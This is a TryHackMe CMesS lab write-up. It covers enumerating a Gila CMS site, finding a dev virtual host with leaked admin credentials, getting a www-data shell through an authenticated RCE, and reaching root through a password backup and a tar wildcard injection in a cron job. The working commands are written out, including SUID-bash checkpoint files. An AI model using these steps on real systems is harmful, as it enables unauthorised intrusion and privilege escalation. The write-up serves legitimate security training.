# CMesS - TryHackMe

Linux machine (Ubuntu 16.04) running SSH and a website built on Gila CMS. The path runs
through the CMS version leaked by `package.json`, a development virtual host found by fuzzing
the `Host` header, admin credentials left in a development log, an authenticated RCE in Gila
CMS 1.10.9, a world-readable password backup in `/opt`, and a tar wildcard injection in a
root cron job.

Target: `10.65.159.220` (`cmess.thm`)

The room was completed over several sessions and the target IP changed on every restart, so
`/etc/hosts` had to be updated each time. The commands below all use the IP from the first
session.

---

## Reconnaissance

```bash
nmap -sV -sC -oN scan.txt 10.65.159.220
```

| Service | Port | Notes |
|---|---|---|
| SSH (OpenSSH 7.2p2 Ubuntu) | 22 | Later access as `andre` |
| HTTP (Apache 2.4.18) | 80 | `http-generator: Gila CMS`, `robots.txt` with `/src/`, `/themes/`, `/lib/` |

The room gives the domain `cmess.thm`:

```bash
echo "10.65.159.220 cmess.thm" | sudo tee -a /etc/hosts
```

---

## Enumeration

### Gila CMS

nmap already identifies the CMS, so the first check is for public exploits:

```bash
searchsploit gila
```

```
Gila CMS 1.10.9 - Remote Code Execution (RCE)      | php/webapps/51569.py
Gila CMS 1.11.8 - 'query' SQL Injection            | php/webapps/48590.py
Gila CMS 1.9.1 - Cross-Site Scripting              | php/webapps/46557.txt
Gila CMS 2.0.0 - Remote Code Execution (Unaut      | php/webapps/49412.py
Gila CMS < 1.11.1 - Local File Inclusion           | multiple/webapps/47407.txt
```

Choosing between them needs the exact version.

```bash
gobuster dir -u http://10.65.159.220 -w /usr/share/dirb/wordlists/common.txt
```

The results include `/admin` and `/login` (the login page), `/api`, `/src`, `/tmp`, `/lib`
and `/themes`. The site itself does not show a version, but Gila keeps it in a package file:

```bash
curl -s http://10.65.159.220/src/core/package.json
```

```
"name": "Gila CMS", "version": "1.10.9"
```

Version 1.10.9 matches exploit 51569, an authenticated RCE. Running it needs valid admin
credentials.

### Virtual host fuzzing

With a domain name available, other virtual hosts on the same IP can be found by fuzzing the
`Host` header:

```bash
ffuf -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -u http://cmess.thm -H 'Host: FUZZ.cmess.thm' -fw 522
```

```
dev
```

Every non-existent host returns the same default page of 522 words. That value comes from a
first run without filters, and `-fw 522` hides those responses. The only result left is
`dev`:

```bash
echo "10.65.159.220 dev.cmess.thm" | sudo tee -a /etc/hosts
```

### Development log

`http://dev.cmess.thm` hosts a development log. In it, `andre` asks for a reset of his admin
panel password and support replies with the new password in clear text. The same log
mentions that a misconfigured `.htaccess` on the live site has not been fixed yet.

---

## Exploitation

With `andre`'s credentials the Gila admin panel login works, and exploit 51569 can run. A
listener on the attacker machine:

```bash
nc -lnvp 4444
```

After running the exploit, the listener receives a shell as `www-data` in
`/var/www/html/tmp`, the directory holding the uploaded `shell.php7`.

The `.htaccess` mentioned in the development log is in the same directory:

```bash
cat /var/www/html/tmp/.htaccess
```

```
<Files *.php>
deny from all
</Files>
```

The rule only blocks `*.php`, so a `.php7` file is still executed.

### Shell stabilization

The shell is stabilized without Python, using `script`:

```bash
script -qc /bin/bash /dev/null
# Ctrl+Z, then on the attacker machine:
stty raw -echo; fg
# back on the target:
export TERM=xterm
export SHELL=bash
```

---

## Privilege Escalation

### Local enumeration

`sudo -l` gives nothing, and the SUID and SGID binaries are the standard ones. The system
crontab has a job run by root:

```bash
cat /etc/crontab
```

```
*/2 * * * * root cd /home/andre/backup && tar -zcf /tmp/andre_backup.tar.gz *
```

Every two minutes root runs `tar` with a `*` inside `/home/andre/backup`. Creating files in
that directory requires being `andre` first, and `/home/andre` is not readable by
`www-data`.

### www-data to andre

`find / -user andre` and `find / -group andre` only return `/home/andre`. The backup
locations are checked next:

```bash
ls -la /opt /var/backups
cat /opt/.password.bak
```

`/opt/.password.bak` belongs to another user but is readable by everyone, and it holds
`andre`'s backup password. The password from the development log does not work for `andre`
over SSH, but this one works with `su`:

```bash
su andre
cat /home/andre/user.txt
```

Shell as `andre`, and the user flag in `/home/andre/user.txt`. The backup directory is
writable by `andre`, and it contains a note:

```bash
ls -la /home/andre/backup
cat /home/andre/backup/note
```

```
Anything in here will be backed up!
```

### andre to root

From here the chain continues over SSH as `andre`, without repeating the web exploit:

```bash
ssh andre@10.65.159.220
cd /home/andre/backup
echo 'chmod u+s /bin/bash' > shell.sh
chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

When the cron job runs, the shell expands `*` into the file names in the directory. Two of
those names start with `--`, so `tar` reads them as options: `--checkpoint=1` sets a
checkpoint on every record, and `--checkpoint-action=exec=sh shell.sh` runs the script as
root at each checkpoint. `touch --` is needed to create files whose names start with a dash.

After the next run of the cron job, `/bin/bash` has the SUID bit:

```bash
/bin/bash -p
whoami
```

`-p` keeps the effective UID instead of dropping it to the real user. The shell runs as
`root`, and the root flag is in `/root/root.txt`.

### Cleanup

Remove the SUID bit from `/bin/bash` (`chmod u-s /bin/bash`) and delete `shell.sh` and the
two `--checkpoint` files from `/home/andre/backup`.

---

## Key Takeaways

- `src/core/package.json` gave the exact Gila CMS version, which matched exploit 51569.
- The credentials for the authenticated exploit were not on the main site but on
  `dev.cmess.thm`, found by fuzzing the `Host` header with ffuf.
- The `.htaccess` in `/tmp` only denied `*.php`, so the uploaded `.php7` shell still ran.
- `andre`'s password was in `/opt/.password.bak`, a file owned by another user but readable
  by everyone.
- A root cron job running `tar ... *` in a directory writable by `andre` allowed option
  injection through file names.

---

## Disclaimer

This lab was completed in a controlled environment provided by TryHackMe. All actions were
performed strictly for educational purposes.
